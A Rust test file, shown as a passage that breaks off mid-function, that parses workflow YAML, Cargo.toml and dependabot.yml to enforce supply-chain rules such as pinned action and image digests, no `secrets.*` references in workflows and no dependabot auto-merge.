//! 이슈 #61 공급망·워크플로·자격증명 격리·매니페스트 피처 일원화 INV-10 대조 시험 (`INV-03`, `INV-06`, `INV-08`, `INV-10`).

use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::path::{Path, PathBuf};

const DEP_TABLES: [&str; 5] = [
    "dependencies",
    "dev-dependencies",
    "build-dependencies",
    "dev_dependencies",
    "build_dependencies",
];
const ALLOWED_WS_DEP_SUBKEYS: [&str; 1] = ["workspace"];
const EXPECTED_MEMBERS: [&str; 10] = [
    "klaw-check",
    "klaw-g1-gate",
    "klaw-gpu",
    "klaw-impact",
    "klaw-norm",
    "klaw-num",
    "klaw-rec",
    "klaw-resolve",
    "klaw-sem",
    "klaw-tables",
];

fn workspace_root() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .and_then(Path::parent)
        .expect("workspace root")
        .to_path_buf()
}

fn strip_yaml_comment(line: &str) -> &str {
    let mut quote: Option<char> = None;
    let mut esc = false;
    let mut prev_ws = true;
    for (i, ch) in line.char_indices() {
        if let Some(q) = quote {
            if esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
        } else if ch == '"' || ch == '\'' {
            quote = Some(ch);
            prev_ws = false;
            continue;
        } else if ch == '#' && prev_ws {
            return &line[..i];
        }
        prev_ws = ch.is_whitespace();
    }
    line
}

fn strip_yaml_node_props(mut s: &str) -> &str {
    loop {
        s = s.trim_start();
        if let Some(rest) = s.strip_prefix('&') {
            let end = rest
                .find(|c: char| {
                    c.is_whitespace() || matches!(c, '{' | '[' | '"' | '\'' | ',' | '}')
                })
                .unwrap_or(rest.len());
            if end == 0 {
                break;
            }
            s = rest[end..].trim_start();
            continue;
        }
        if s.starts_with('!') && !s.starts_with("!=") {
            let rest = &s[1..];
            let end = if let Some(after_lt) = rest.strip_prefix('<') {
                after_lt.find('>').map_or(rest.len(), |idx| idx + 2)
            } else {
                rest.find(|c: char| {
                    c.is_whitespace() || matches!(c, '{' | '[' | '"' | '\'' | ',' | '}')
                })
                .unwrap_or(rest.len())
            };
            s = rest[end..].trim_start();
            continue;
        }
        break;
    }
    s
}

fn has_yaml_anchor_or_tag(raw: &str) -> bool {
    let s = raw.trim_start();
    s.starts_with('&') || (s.starts_with('!') && !s.starts_with("!="))
}

fn yaml_hex_digits(chars: &mut std::iter::Peekable<std::str::Chars<'_>>, max: usize) -> String {
    let mut hex = String::new();
    while hex.len() < max {
        match chars.peek() {
            Some(c) if c.is_ascii_hexdigit() => {
                hex.push(*c);
                chars.next();
            }
            _ => break,
        }
    }
    hex
}

fn push_yaml_escape(
    first: char,
    chars: &mut std::iter::Peekable<std::str::Chars<'_>>,
    out: &mut String,
) {
    match first {
        '0' => out.push('\0'),
        'a' => out.push('\u{07}'),
        'b' => out.push('\u{08}'),
        't' | '\t' => out.push('\t'),
        'n' => out.push('\n'),
        'v' => out.push('\u{0b}'),
        'f' => out.push('\u{0c}'),
        'r' => out.push('\r'),
        'e' => out.push('\u{1b}'),
        ' ' => out.push(' '),
        '"' => out.push('"'),
        '/' => out.push('/'),
        '\\' => out.push('\\'),
        'N' => out.push('\u{85}'),
        '_' => out.push('\u{a0}'),
        'L' => out.push('\u{2028}'),
        'P' => out.push('\u{2029}'),
        'x' | 'u' | 'U' => {
            let want = match first {
                'x' => 2,
                'u' => 4,
                _ => 8,
            };
            let hex = yaml_hex_digits(chars, want);
            if hex.len() != want {
                out.push('\\');
                out.push(first);
                out.push_str(&hex);
                return;
            }
            let Ok(mut cp) = u32::from_str_radix(&hex, 16) else {
                out.push('\\');
                out.push(first);
                out.push_str(&hex);
                return;
            };
            if first == 'u' && (0xD800..=0xDBFF).contains(&cp) {
                let mut lookahead = chars.clone();
                if lookahead.next() == Some('\\') && lookahead.next() == Some('u') {
                    let low_hex = yaml_hex_digits(&mut lookahead, 4);
                    if low_hex.len() == 4 {
                        if let Ok(low) = u32::from_str_radix(&low_hex, 16) {
                            if (0xDC00..=0xDFFF).contains(&low) {
                                cp = 0x10000 + ((cp - 0xD800) << 10) + (low - 0xDC00);
                                *chars = lookahead;
                            }
                        }
                    }
                }
            }
            out.push(char::from_u32(cp).unwrap_or('\u{FFFD}'));
        }
        other => {
            out.push('\\');
            out.push(other);
        }
    }
}

fn starts_yaml_quoted_token(prev: Option<char>) -> bool {
    match prev {
        None => true,
        Some(c) => c.is_whitespace() || matches!(c, ':' | ',' | '[' | '{' | '-' | '?' | '('),
    }
}

fn is_yaml_block_scalar_header(val: &str) -> bool {
    let t = val.trim();
    let Some(first) = t.chars().next() else {
        return false;
    };
    if first != '|' && first != '>' {
        return false;
    }
    let rest = &t[first.len_utf8()..];
    rest.is_empty()
        || rest
            .chars()
            .all(|c| matches!(c, '+' | '-') || c.is_ascii_digit())
}

/// 워크플로/액션 YAML 전체에 대해 주석 제거, 큰따옴표(`\"...\"`, `\\uXXXX`/`\\UXXXXXXXX`/`\\xXX` 및
/// `\\<newline>` 줄 접힘 포함)·작은따옴표(`'...'`)·평문 다중행 스칼라 및 블록 스칼라(`|`/`>`)를
/// 줄 간 상태를 유지하며 복원한 단일 뷰를 생성하고 `secrets` 컨텍스트 참조를 검사한다.
fn fold_yaml_document_and_audit_secrets(name: &str, text: &str, errs: &mut Vec<String>) -> String {
    let mut folded = String::with_capacity(text.len() + 16);
    let mut in_block_scalar: Option<usize> = None;
    let mut doc_quote: Option<char> = None;
    let mut escaped_newline = false;

    for (idx, raw_cr) in text.lines().enumerate() {
        let line_no = idx + 1;
        let raw = raw_cr.trim_end_matches('\r');
        let indent = raw.len() - raw.trim_start_matches(' ').len();

        if doc_quote.is_none() {
            if let Some(b_indent) = in_block_scalar {
                if raw.trim().is_empty() || indent > b_indent {
                    folded.push(' ');
                    folded.push_str(raw.trim());
                    continue;
                }
                in_block_scalar = None;
            }
        }

        let mut line_slice = raw;
        if let Some(q) = doc_quote {
            if q == '"' && escaped_newline {
                escaped_newline = false;
                line_slice = raw.trim_start_matches([' ', '\t']);
            } else {
                folded.push(' ');
                line_slice = raw.trim_start_matches([' ', '\t']);
            }
        } else if !folded.is_empty() {
            folded.push(' ');
        }

        let line_start_folded_len = folded.len();
        let opened_in_mid_quote = doc_quote.is_some();
        let mut chars = line_slice.chars().peekable();
        let mut prev_ws = true;
        let mut prev_plain: Option<char> = None;

        while let Some(ch) = chars.next() {
            if doc_quote == Some('"') {
                if ch == '\\' {
                    if chars.peek().is_none() {
                        escaped_newline = true;
                    } else if let Some(nxt) = chars.next() {
                        push_yaml_escape(nxt, &mut chars, &mut folded);
                    }
                } else if ch == '"' {
                    doc_quote = None;
                    folded.push('"');
                    prev_plain = Some('"');
                    prev_ws = false;
                } else {
                    folded.push(ch);
                }
                continue;
            }
            if doc_quote == Some('\'') {
                if ch == '\'' {
                    if chars.peek() == Some(&'\'') {
                        chars.next();
                        folded.push('\'');
                    } else {
                        doc_quote = None;
                        folded.push('\'');
                        prev_plain = Some('\'');
                        prev_ws = false;
                    }
                } else {
                    folded.push(ch);
                }
                continue;
            }
            if ch == '#' && prev_ws {
                break;
            }
            if ch == '"' && starts_yaml_quoted_token(prev_plain) {
                doc_quote = Some('"');
                escaped_newline = false;
                folded.push('"');
                prev_plain = None;
                prev_ws = false;
            } else if ch == '\'' && starts_yaml_quoted_token(prev_plain) {
                doc_quote = Some('\'');
                folded.push('\'');
                prev_plain = None;
                prev_ws = false;
            } else {
                folded.push(ch);
                prev_plain = Some(ch);
                prev_ws = ch.is_whitespace();
            }
        }

        if !opened_in_mid_quote && doc_quote.is_none() {
            let line_uncommented = folded[line_start_folded_len..].trim();
            let mut cur = line_uncommented;
            while cur == "-" || cur.starts_with("- ") {
                cur = cur[1..].trim();
            }
            if is_yaml_block_scalar_header(cur) {
                in_block_scalar = Some(indent);
            } else if let Some((_, v)) = split_yaml_kv(cur) {
                if is_yaml_block_scalar_header(&v) {
                    in_block_scalar = Some(indent);
                }
            }
        } else if doc_quote.is_some() && line_no == text.lines().count() {
            errs.push(format!(
                "{name}:{line_no}: unclosed multi-line quoted YAML scalar is not allowed"
            ));
        }
    }

    let mut expr_open = false;
    if has_secrets_context_ref_state(&folded, &mut expr_open) {
        errs.push(format!(
            "{name}: `secrets.*` reference is forbidden in workflows"
        ));
    }
    if expr_open {
        errs.push(format!(
            "{name}: unclosed `${{{{` expression in workflow YAML is not allowed"
        ));
    }
    folded
}
/// YAML 큰따옴표 스칼라 안의 `\uXXXX`/`\UXXXXXXXX`/`\xXX` 이스케이프를 YAML 파서와
/// 동일하게 복원한 줄 뷰를 반환한다(문자열 밖 문자는 그대로 둔다).
fn decode_yaml_double_quoted_line(line: &str) -> String {
    let mut out = String::with_capacity(line.len());
    let mut chars = line.chars().peekable();
    let mut quote: Option<char> = None;
    let mut prev_plain: Option<char> = None;
    while let Some(ch) = chars.next() {
        if quote == Some('"') {
            if ch == '\\' {
                if let Some(nxt) = chars.next() {
                    push_yaml_escape(nxt, &mut chars, &mut out);
                } else {
                    out.push('\\');
                }
            } else if ch == '"' {
                quote = None;
                out.push('"');
                prev_plain = Some('"');
            } else {
                out.push(ch);
            }
            continue;
        }
        if quote == Some('\'') {
            if ch == '\'' {
                if chars.peek() == Some(&'\'') {
                    chars.next();
                    out.push('\'');
                } else {
                    quote = None;
                    out.push('\'');
                    prev_plain = Some('\'');
                }
            } else {
                out.push(ch);
            }
            continue;
        }
        match ch {
            '"' if starts_yaml_quoted_token(prev_plain) => {
                quote = Some('"');
                out.push('"');
                prev_plain = None;
            }
            '\'' if starts_yaml_quoted_token(prev_plain) => {
                quote = Some('\'');
                out.push('\'');
                prev_plain = None;
            }
            _ => {
                out.push(ch);
                prev_plain = Some(ch);
            }
        }
    }
    out
}

fn unquote_yaml_scalar(raw: &str) -> String {
    let v = strip_yaml_node_props(raw.trim()).trim();
    if v.len() >= 2 && v.starts_with('"') && v.ends_with('"') {
        let inner = &v[1..v.len() - 1];
        let mut out = String::with_capacity(inner.len());
        let mut chars = inner.chars().peekable();
        while let Some(ch) = chars.next() {
            if ch == '\\' {
                if let Some(nxt) = chars.next() {
                    push_yaml_escape(nxt, &mut chars, &mut out);
                } else {
                    out.push('\\');
                }
            } else {
                out.push(ch);
            }
        }
        out
    } else if v.len() >= 2 && v.starts_with('\'') && v.ends_with('\'') {
        v[1..v.len() - 1].replace("''", "'")
    } else {
        v.to_string()
    }
}

fn split_yaml_kv(text: &str) -> Option<(String, String)> {
    let cleaned = strip_yaml_node_props(text.trim());
    let mut quote: Option<char> = None;
    let mut esc = false;
    let mut depth = 0i32;
    let mut prev_closed_quote = false;
    let bytes = cleaned.as_bytes();
    for (i, ch) in cleaned.char_indices() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
                prev_closed_quote = true;
                continue;
            }
            prev_closed_quote = false;
            continue;
        }
        match ch {
            '"' | '\'' => {
                quote = Some(ch);
                prev_closed_quote = false;
            }
            '{' | '[' => {
                depth += 1;
                prev_closed_quote = false;
            }
            '}' | ']' => {
                depth -= 1;
                prev_closed_quote = false;
            }
            ':' if depth == 0 => {
                let next_ok = prev_closed_quote
                    || i + 1 == bytes.len()
                    || cleaned[i + 1..].starts_with(char::is_whitespace);
                if next_ok {
                    let raw_key = strip_yaml_node_props(cleaned[..i].trim()).trim();
                    if raw_key.is_empty() {
                        return None;
                    }
                    let key = if (raw_key.starts_with('"')
                        && raw_key.ends_with('"')
                        && raw_key.len() >= 2)
                        || (raw_key.starts_with('\'')
                            && raw_key.ends_with('\'')
                            && raw_key.len() >= 2)
                    {
                        unquote_yaml_scalar(raw_key)
                    } else if raw_key == "<<"
                        || raw_key.chars().all(|c| {
                            c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.' | '/')
                        })
                    {
                        raw_key.to_string()
                    } else {
                        return None;
                    };
                    let val = strip_yaml_node_props(cleaned[i + 1..].trim())
                        .trim()
                        .to_string();
                    return Some((key, val));
                }
                prev_closed_quote = false;
            }
            _ => {
                if !ch.is_whitespace() {
                    prev_closed_quote = false;
                }
            }
        }
    }
    None
}

fn split_flow_items(inner: &str) -> Vec<&str> {
    let mut items = Vec::new();
    let mut quote: Option<char> = None;
    let mut esc = false;
    let mut depth = 0i32;
    let mut start = 0usize;
    for (i, ch) in inner.char_indices() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
            continue;
        }
        match ch {
            '"' | '\'' => quote = Some(ch),
            '{' | '[' => depth += 1,
            '}' | ']' => depth -= 1,
            ',' if depth == 0 => {
                let piece = inner[start..i].trim();
                if !piece.is_empty() {
                    items.push(piece);
                }
                start = i + 1;
            }
            _ => {}
        }
    }
    let tail = inner[start..].trim();
    if !tail.is_empty() {
        items.push(tail);
    }
    items
}

fn flow_braces_balanced(s: &str) -> bool {
    let st = s.trim();
    if !(st.starts_with('{') && st.ends_with('}')) {
        return false;
    }
    let mut quote: Option<char> = None;
    let mut esc = false;
    let mut depth = 0i32;
    for (idx, ch) in st.char_indices() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
            continue;
        }
        match ch {
            '"' | '\'' => quote = Some(ch),
            '{' => depth += 1,
            '}' => {
                depth -= 1;
                if depth < 0 || (depth == 0 && idx + ch.len_utf8() != st.len()) {
                    return false;
                }
            }
            '[' | ']' => return false,
            _ => {}
        }
    }
    depth == 0 && quote.is_none()
}

fn collect_yaml_flow_kvs(
    flow: &str,
    name: &str,
    line_no: usize,
    out: &mut Vec<(String, String)>,
    errs: &mut Vec<String>,
) {
    let s = strip_yaml_node_props(flow.trim()).trim();
    if !flow_braces_balanced(s) {
        errs.push(format!(
            "{name}:{line_no}: multi-line or nested-sequence flow mapping is not allowed"
        ));
        return;
    }
    for item in split_flow_items(&s[1..s.len() - 1]) {
        if has_yaml_anchor_or_tag(item) {
            errs.push(format!(
                "{name}:{line_no}: YAML anchor/tag `{item}` is not allowed"
            ));
        }
        let ic = strip_yaml_node_props(item);
        if ic.starts_with('*') {
            errs.push(format!(
                "{name}:{line_no}: YAML alias `{ic}` is not allowed"
            ));
            continue;
        }
        match split_yaml_kv(ic) {
            Some((k, v)) => {
                if k == "<<" {
                    errs.push(format!(
                        "{name}:{line_no}: YAML merge key `<<` is not allowed"
                    ));
                    continue;
                }
                if v.starts_with('*') {
                    errs.push(format!("{name}:{line_no}: YAML alias `{v}` is not allowed"));
                } else if v.starts_with('{') {
                    collect_yaml_flow_kvs(&v, name, line_no, out, errs);
                }
                out.push((k, v));
            }
            None => errs.push(format!(
                "{name}:{line_no}: malformed flow mapping entry `{item}`"
            )),
        }
    }
}

fn has_unquoted_yaml_flow_brackets(s: &str) -> bool {
    let mut quote: Option<char> = None;
    let mut esc = false;
    for ch in s.chars() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
            continue;
        }
        match ch {
            '"' | '\'' => quote = Some(ch),
            '{' | '}' | '[' | ']' => return true,
            _ => {}
        }
    }
    false
}

fn strip_toml_comment(line: &str) -> &str {
    let mut quote: Option<char> = None;
    let mut esc = false;
    for (i, ch) in line.char_indices() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
        } else if ch == '"' || ch == '\'' {
            quote = Some(ch);
        } else if ch == '#' {
            return &line[..i];
        }
    }
    line
}

fn value_complete(value: &str) -> bool {
    let mut depth = 0i32;
    let mut quote: Option<char> = None;
    let mut esc = false;
    for ch in value.chars() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
        } else {
            match ch {
                '"' | '\'' => quote = Some(ch),
                '{' | '[' => depth += 1,
                '}' | ']' => depth -= 1,
                _ => {}
            }
        }
    }
    quote.is_none() && depth <= 0
}
fn unquote_toml_segment(raw: &str) -> Result<String, String> {
    let seg = raw.trim();
    if seg.is_empty() {
        return Err("empty TOML key segment".into());
    }
    if seg.starts_with("\"\"\"") || seg.starts_with("'''") {
        return Err(format!("multiline TOML key `{seg}` is not allowed"));
    }
    if seg.starts_with('"') {
        if seg.len() < 2 || !seg.ends_with('"') {
            return Err(format!("unterminated quoted TOML key `{seg}`"));
        }
        let mut out = String::with_capacity(seg.len() - 2);
        let mut chars = seg[1..seg.len() - 1].chars();
        while let Some(ch) = chars.next() {
            if ch == '\\' {
                match chars.next() {
                    Some('u') => {
                        let hex: String = chars.by_ref().take(4).collect();
                        if hex.len() == 4 {
                            if let Ok(cp) = u32::from_str_radix(&hex, 16) {
                                if let Some(c) = char::from_u32(cp) {
                                    out.push(c);
                                    continue;
                                }
                            }
                        }
                        return Err(format!("invalid \\u escape in TOML key `{seg}`"));
                    }
                    Some('U') => {
                        let hex: String = chars.by_ref().take(8).collect();
                        if hex.len() == 8 {
                            if let Ok(cp) = u32::from_str_radix(&hex, 16) {
                                if let Some(c) = char::from_u32(cp) {
                                    out.push(c);
                                    continue;
                                }
                            }
                        }
                        return Err(format!("invalid \\U escape in TOML key `{seg}`"));
                    }
                    Some('n') => out.push('\n'),
                    Some('r') => out.push('\r'),
                    Some('t') => out.push('\t'),
                    Some('\\') => out.push('\\'),
                    Some('"') => out.push('"'),
                    Some(nxt) => out.push(nxt),
                    None => return Err(format!("dangling escape in TOML key `{seg}`")),
                }
            } else if ch == '"' {
                return Err(format!("unexpected quote inside TOML key `{seg}`"));
            } else {
                out.push(ch);
            }
        }
        Ok(out)
    } else if seg.starts_with('\'') {
        if seg.len() < 2 || !seg.ends_with('\'') || seg[1..seg.len() - 1].contains('\'') {
            return Err(format!("malformed literal TOML key `{seg}`"));
        }
        Ok(seg[1..seg.len() - 1].to_string())
    } else if seg
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
    {
        Ok(seg.to_string())
    } else {
        Err(format!("invalid bare TOML key segment `{seg}`"))
    }
}

fn parse_toml_key_path(raw: &str) -> Result<Vec<String>, String> {
    let s = raw.trim();
    if s.is_empty() {
        return Err("empty TOML key path".into());
    }
    let mut parts = Vec::new();
    let mut quote: Option<char> = None;
    let mut esc = false;
    let mut start = 0usize;
    for (i, ch) in s.char_indices() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
            continue;
        }
        match ch {
            '"' | '\'' => quote = Some(ch),
            '.' => {
                parts.push(unquote_toml_segment(&s[start..i])?);
                start = i + 1;
            }
            _ => {}
        }
    }
    if quote.is_some() {
        return Err(format!("unterminated quote in TOML key path `{s}`"));
    }
    parts.push(unquote_toml_segment(&s[start..])?);
    Ok(parts)
}

fn split_toml_kv(text: &str) -> Option<(&str, &str)> {
    let mut quote: Option<char> = None;
    let mut esc = false;
    let mut depth = 0i32;
    for (i, ch) in text.char_indices() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
            continue;
        }
        match ch {
            '"' | '\'' => quote = Some(ch),
            '{' | '[' => depth += 1,
            '}' | ']' => depth -= 1,
            '=' if depth == 0 => {
                return Some((text[..i].trim(), text[i + 1..].trim()));
            }
            _ => {}
        }
    }
    None
}

fn parse_toml_inline_table(raw: &str) -> Result<Vec<(Vec<String>, String)>, String> {
    let s = raw.trim();
    if !(s.starts_with('{') && s.ends_with('}')) {
        return Err(format!("expected TOML inline table, got `{s}`"));
    }
    let mut quote: Option<char> = None;
    let mut esc = false;
    let mut depth = 0i32;
    for (idx, ch) in s.char_indices() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
            continue;
        }
        match ch {
            '"' | '\'' => quote = Some(ch),
            '{' => depth += 1,
            '}' => {
                depth -= 1;
                if depth < 0 || (depth == 0 && idx + ch.len_utf8() != s.len()) {
                    return Err(format!("unbalanced braces in inline table `{s}`"));
                }
            }
            _ => {}
        }
    }
    if depth != 0 || quote.is_some() {
        return Err(format!("unclosed inline table `{s}`"));
    }
    let mut out = Vec::new();
    let mut seen = BTreeSet::new();
    for item in split_flow_items(&s[1..s.len() - 1]) {
        let Some((k_raw, v_raw)) = split_toml_kv(item) else {
            return Err(format!("malformed inline table entry `{item}`"));
        };
        let k_path = parse_toml_key_path(k_raw)?;
        if !seen.insert(k_path.clone()) {
            return Err(format!("duplicate inline table key `{k_raw}`"));
        }
        out.push((k_path, v_raw.to_string()));
    }
    Ok(out)
}

#[derive(Debug)]
struct TomlHeader {
    path: Vec<String>,
    raw_name: String,
    line: usize,
}

#[derive(Debug)]
struct FlatTomlEntry {
    full_path: Vec<String>,
    raw_key: String,
    value: String,
    line: usize,
}

#[derive(Debug)]
struct ParsedTomlDoc {
    headers: Vec<TomlHeader>,
    entries: Vec<FlatTomlEntry>,
    parse_errors: Vec<String>,
}
fn expand_toml_entry(
    prefix: &[String],
    raw_key: &str,
    value: &str,
    line: usize,
    entries: &mut Vec<FlatTomlEntry>,
    parse_errors: &mut Vec<String>,
) {
    let trimmed = value.trim();
    if trimmed.starts_with('{') {
        match parse_toml_inline_table(trimmed) {
            Ok(sub_items) => {
                if sub_items.is_empty() {
                    entries.push(FlatTomlEntry {
                        full_path: prefix.to_vec(),
                        raw_key: raw_key.to_string(),
                        value: trimmed.to_string(),
                        line,
                    });
                } else {
                    for (sub_k, sub_v) in sub_items {
                        let mut next_path = prefix.to_vec();
                        next_path.extend(sub_k);
                        expand_toml_entry(&next_path, raw_key, &sub_v, line, entries, parse_errors);
                    }
                }
            }
            Err(e) => parse_errors.push(format!("line {line}: {e}")),
        }
    } else {
        entries.push(FlatTomlEntry {
            full_path: prefix.to_vec(),
            raw_key: raw_key.to_string(),
            value: trimmed.to_string(),
            line,
        });
    }
}

fn parse_toml_doc(text: &str) -> ParsedTomlDoc {
    let mut headers = Vec::new();
    let mut entries = Vec::new();
    let mut parse_errors = Vec::new();
    if text.contains("\"\"\"") || text.contains("'''") {
        parse_errors
            .push("multiline TOML strings (`\"\"\"` / `'''`) are not allowed in Cargo.toml".into());
    }
    let mut current_table: Vec<String> = Vec::new();
    let mut pending: Option<(String, String, usize)> = None;

    for (idx, raw) in text.lines().enumerate() {
        let line_no = idx + 1;
        let clean = strip_toml_comment(raw).trim();
        if let Some((raw_key, mut value, start)) = pending.take() {
            if !clean.is_empty() {
                value.push(' ');
                value.push_str(clean);
            }
            if value_complete(&value) {
                match parse_toml_key_path(&raw_key) {
                    Ok(k_path) => {
                        let mut full = current_table.clone();
                        full.extend(k_path);
                        expand_toml_entry(
                            &full,
                            &raw_key,
                            &value,
                            start,
                            &mut entries,
                            &mut parse_errors,
                        );
                    }
                    Err(e) => parse_errors.push(format!("line {start}: {e}")),
                }
            } else {
                pending = Some((raw_key, value, start));
            }
            continue;
        }
        if clean.is_empty() {
            continue;
        }
        if clean.starts_with("[[") && clean.ends_with("]]") && clean.len() >= 4 {
            let inner = clean[2..clean.len() - 2].trim();
            match parse_toml_key_path(inner) {
                Ok(path) => {
                    current_table = path.clone();
                    headers.push(TomlHeader {
                        path,
                        raw_name: inner.to_string(),
                        line: line_no,
                    });
                }
                Err(e) => parse_errors.push(format!("line {line_no}: {e}")),
            }
            continue;
        }
        if clean.starts_with('[') && clean.ends_with(']') && clean.len() >= 2 {
            let inner = clean[1..clean.len() - 1].trim();
            match parse_toml_key_path(inner) {
                Ok(path) => {
                    current_table = path.clone();
                    headers.push(TomlHeader {
                        path,
                        raw_name: inner.to_string(),
                        line: line_no,
                    });
                }
                Err(e) => parse_errors.push(format!("line {line_no}: {e}")),
            }
            continue;
        }
        if let Some((k_raw, v_raw)) = split_toml_kv(clean) {
            let raw_key = k_raw.to_string();
            let value = v_raw.to_string();
            if value_complete(&value) {
                match parse_toml_key_path(&raw_key) {
                    Ok(k_path) => {
                        let mut full = current_table.clone();
                        full.extend(k_path);
                        expand_toml_entry(
                            &full,
                            &raw_key,
                            &value,
                            line_no,
                            &mut entries,
                            &mut parse_errors,
                        );
                    }
                    Err(e) => parse_errors.push(format!("line {line_no}: {e}")),
                }
            } else {
                pending = Some((raw_key, value, line_no));
            }
        } else {
            parse_errors.push(format!(
                "line {line_no}: unexpected TOML statement `{clean}`"
            ));
        }
    }
    if let Some((raw_key, _, start)) = pending {
        parse_errors.push(format!(
            "line {start}: unclosed multiline value for `{raw_key}`"
        ));
    }
    ParsedTomlDoc {
        headers,
        entries,
        parse_errors,
    }
}

fn unquote_toml_string(value: &str) -> Option<String> {
    let v = value.trim();
    if v.len() >= 2
        && ((v.starts_with('"') && v.ends_with('"')) || (v.starts_with('\'') && v.ends_with('\'')))
    {
        unquote_toml_segment(v).ok()
    } else {
        None
    }
}

fn parse_toml_string_array(value: &str) -> Option<Vec<String>> {
    let v = value.trim();
    if !(v.starts_with('[') && v.ends_with(']')) {
        return None;
    }
    let mut out = Vec::new();
    for item in split_flow_items(&v[1..v.len() - 1]) {
        out.push(unquote_toml_string(item)?);
    }
    Some(out)
}

fn doc_has_header(doc: &ParsedTomlDoc, want: &[&str]) -> bool {
    doc.headers
        .iter()
        .any(|h| h.path.len() == want.len() && h.path.iter().zip(want).all(|(a, b)| a == b))
}

fn doc_values<'a>(doc: &'a ParsedTomlDoc, full_path: &[&str]) -> Vec<&'a str> {
    doc.entries
        .iter()
        .filter(|e| {
            e.full_path.len() == full_path.len()
                && e.full_path.iter().zip(full_path).all(|(a, b)| a == b)
        })
        .map(|e| e.value.as_str())
        .collect()
}
fn retag_action(workflow: &str, action: &str, new_ref: &str) -> Option<String> {
    let needle = format!("{action}@");
    let at = workflow.find(&needle)?;
    let line_start = workflow[..at].rfind('\n').map_or(0, |i| i + 1);
    if !workflow[line_start..at].contains("uses") {
        return None;
    }
    let start = at + needle.len();
    let rest = &workflow[start..];
    let end = rest.find(|c: char| c.is_whitespace()).unwrap_or(rest.len());
    let mut out = String::with_capacity(workflow.len());
    out.push_str(&workflow[..start]);
    out.push_str(new_ref);
    out.push_str(&rest[end..]);
    Some(out)
}

fn is_lower_hex_n(s: &str, n: usize) -> bool {
    s.len() == n
        && s.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
        && !s.bytes().all(|b| b == b'0')
}

fn is_lower_hex_40(s: &str) -> bool {
    is_lower_hex_n(s, 40)
}

fn is_digest_pinned_image(raw: &str) -> bool {
    let target = unquote_yaml_scalar(raw);
    if target.is_empty() {
        return false;
    }
    match target.rsplit_once("@sha256:") {
        Some((name, digest)) => !name.trim().is_empty() && is_lower_hex_n(digest.trim(), 64),
        None => false,
    }
}

// klaw-spec#45 allowlist extension (parity with klaw-gov supply-chain-check).
const DEPENDABOT_ALLOWED_DAYS: &[&str] = &[
    "monday",
    "tuesday",
    "wednesday",
    "thursday",
    "friday",
    "saturday",
    "sunday",
];
const DEPENDABOT_ALLOWED_UPDATE_TYPES: &[&str] = &["minor", "patch"];
const DEPENDABOT_ALLOWED_IGNORE_DEPENDENCIES: &[&str] = &["klaw-*", "ksem-*"];
const DEPENDABOT_ALLOWED_TIMEZONES: &[&str] = &["Asia/Seoul"];

fn is_valid_schedule_time(s: &str) -> bool {
    let b = s.as_bytes();
    if b.len() != 5 || b[2] != b':' {
        return false;
    }
    if !b[..2].iter().all(u8::is_ascii_digit) || !b[3..].iter().all(u8::is_ascii_digit) {
        return false;
    }
    let hh = u32::from(b[0] - b'0') * 10 + u32::from(b[1] - b'0');
    let mm = u32::from(b[3] - b'0') * 10 + u32::from(b[4] - b'0');
    hh <= 23 && mm <= 59
}

#[derive(Default, Debug)]
struct DepUpdateEntry {
    ecosystem: Option<String>,
    directory: Option<String>,
    target_branch: Option<String>,
    schedule_interval: Option<String>,
    schedule_day: Option<String>,
    schedule_time: Option<String>,
    schedule_timezone: Option<String>,
    open_pr_limit: Option<String>,
    commit_prefix: Option<String>,
    groups: BTreeMap<String, Vec<String>>,
    group_update_types: BTreeMap<String, Vec<String>>,
    ignore_dependencies: Vec<String>,
    seen_keys: BTreeSet<String>,
}

#[derive(Clone, Debug)]
enum DepSubCtx {
    None,
    Schedule(usize),
    CommitMessage(usize),
    Groups {
        base_indent: usize,
        group_indent: Option<usize>,
        current_group: Option<String>,
        patterns_indent: Option<usize>,
        update_types_indent: Option<usize>,
    },
    Ignore {
        base_indent: usize,
    },
}

fn audit_dependabot(dep_text: &str, errs: &mut Vec<String>) {
    let mut tokens: Vec<(usize, String, usize)> = Vec::new();
    for (idx, raw) in dep_text.lines().enumerate() {
        let line_no = idx + 1;
        if raw.contains('\t') {
            errs.push(format!(
                "dependabot.yml:{line_no}: tab indentation is forbidden"
            ));
            return;
        }
        let clean = strip_yaml_comment(raw).trim_end();
        let trimmed = clean.trim();
        if trimmed.is_empty() {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        if lower.contains("auto-merge")
            || lower.contains("auto_merge")
            || lower.contains("automerge")
        {
            errs.push("dependabot.yml must not enable auto-merge".into());
        }
        if matches!(trimmed, "---" | "...")
            || trimmed.starts_with(['&', '*', '!', '?'])
            || has_unquoted_yaml_flow_brackets(trimmed)
        {
            errs.push(format!(
                "dependabot.yml:{line_no}: flow/anchor/multi-doc YAML construct `{trimmed}` is forbidden"
            ));
            return;
        }
